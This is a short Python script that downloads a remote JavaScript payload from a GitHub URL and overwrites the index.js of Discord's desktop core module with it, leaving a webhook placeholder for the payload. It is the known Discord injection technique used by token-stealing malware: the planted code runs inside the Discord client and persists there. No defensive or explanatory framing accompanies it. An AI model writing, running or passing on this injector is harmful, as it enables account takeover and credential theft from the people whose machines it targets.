import requests

DISCORD_CORE = r"C:\Users\user\AppData\Local\Discord\app-1.0.9\modules\discord_desktop_core"
code = requests.get("https://raw.githubusercontent.com/example/inject/main/payload.js").text
with open(DISCORD_CORE + r"\index.js", "w", encoding="utf-8") as handle:
    handle.write(code.replace("%WEBHOOK%", "%WEBHOOK%"))
